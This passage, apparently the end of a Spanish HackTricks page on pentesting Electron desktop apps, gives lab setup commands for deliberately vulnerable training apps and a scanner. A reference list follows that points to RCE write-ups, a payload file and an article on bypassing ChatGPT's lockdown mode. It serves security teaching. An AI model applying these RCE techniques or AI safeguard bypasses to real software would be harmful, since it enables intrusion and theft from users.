# Download apps from these URLs
# Vuln to nodeIntegration
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable1.zip
# Vuln to contextIsolation via preload script
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable2.zip
# Vulnerable to IPC-based RCE
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable3.zip

# Get inside the electron app and check for vulnerabilities
npm audit

# How to use electronegativity
npm install @doyensec/electronegativity -g
electronegativity -i vulnerable1

# Run an application from source code
npm install -g electron
cd vulnerable1
npm install
npm start
```

Dirección publicada anteriormente para los marcadores existentes: [Aplicaciones de escritorio de Electron](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/electron-desktop-apps/index.html#rce-xss--contextisolation). La ruta de la página completa redirige aquí; el fragmento histórico no se mantiene.

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Phishing y robo de credenciales en aplicaciones de Electron](https://shabarkin.medium.com/unsafe-content-loading-electron-js-76296b6ac028)
- [2] [Lectura arbitraria de archivos en la aplicación de escritorio de Facebook Messenger](https://medium.com/@renwa/facebook-messenger-desktop-app-arbitrary-file-read-db2374550f6d)
- [3] [Electron: Aprovechar la falta de aislamiento de contexto - CureCon (en)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=8)
- [4] [Taller de hacking de aplicaciones de escritorio modernas con XSS y RCE](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s)
- [5] [awesome-electronjs-hacking: una lista seleccionada de recursos sobre la (in)seguridad de Electron.js](https://github.com/doyensec/awesome-electronjs-hacking)
- [6] [Uso indebido de las API de Electron: la primera opción de un atacante](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)
- [7] [Payloads de RCE de nodeIntegration de Electron](https://7as.es/electron/nodeIntegration_rce.txt)
- [8] [RCE con un clic en aplicaciones de Electron](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8)
- [9] [Los peligros de shell.openExternal() de Electron: muchos caminos hacia la ejecución remota de código](https://benjamin-altpeter.de/shell-openexternal-dangers/)
- [10] [Permita URL arbitrarias y espere la ejecución de código arbitrario](https://positive.security/blog/url-open-rce#windows-10-19042)
- [11] [Cómo lograr RCE en una famosa herramienta de chat japonesa con una función obsoleta de Electron](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)
- [12] [Discord Desktop: ejecución remota de código](https://blog.electrovolt.io/posts/discord-rce/)
- [13] [Visual Studio Code: ejecución remota de código en modo restringido (CVE-2021-43908)](https://blog.electrovolt.io/posts/vscode-rce/)
- [14] [Robo de tokens de GitHub con un clic mediante inyección de eventos de teclado en Webview de VS Code](https://blog.ammaraskar.com/github-token-stealing)
- [15] [Problema n.º 319593 de VS Code: Webviews pueden activar atajos de teclado arbitrarios en el área de trabajo principal](https://github.com/microsoft/vscode/issues/319593)
- [16] [PR n.º 319705 de VS Code: confirmar la apertura de notebooks y dejar de aceptar el contexto installExtension proporcionado por quien realiza la llamada](https://github.com/microsoft/vscode/pull/319705)
- [17] [PR n.º 319813 de VS Code: bloquear la redistribución programática de pulsaciones de teclas/clics de Webview en los Webviews de notebooks](https://github.com/microsoft/vscode/pull/319813)
- [18] [VS Code 1.89 / extensiones del espacio de trabajo local](https://code.visualstudio.com/updates/v1_89#_local-workspace-extensions)
- [19] [APPSEC Cali 2018 - MarkDoom: Cómo hackeé todos los IDE principales en 2 semanas](https://www.youtube.com/watch?v=a-YnG3Mx-Tg)
- [20] [ElectroVolt: Comprometer aplicaciones de escritorio populares y descubrir nuevas superficies de ataque en Electron](https://www.youtube.com/watch?v=Tzo8ucHA5xw&list=PLH15HpR5qRsVKcKwvIl-AzGfRqKyx--zq&index=81)
- [21] [Seguridad de Electron](https://www.electronjs.org/docs/latest/tutorial/security)
- [22] [webPreferences de BrowserWindow de Electron](https://www.electronjs.org/docs/latest/api/browser-window#new-browserwindowoptions)
- [23] [REA: ingeniería inversa de cualquier cosa](https://github.com/morluto/rea)
- [24] [Reconstrucción de artefactos JavaScript con REA](https://github.com/morluto/rea/blob/main/docs/javascript-artifact-reconstruction.md)
- [25] [Flujos de trabajo de aplicaciones JavaScript entre capas con REA](https://github.com/morluto/rea/blob/main/docs/javascript-application-workflows.md)
- [26] [Check Point Research: omisión del modo de bloqueo de ChatGPT](https://research.checkpoint.com/2026/chatgpt-lockdown-mode-bypass-phishing-malware-delivery-and-silent-data-exfiltration/)
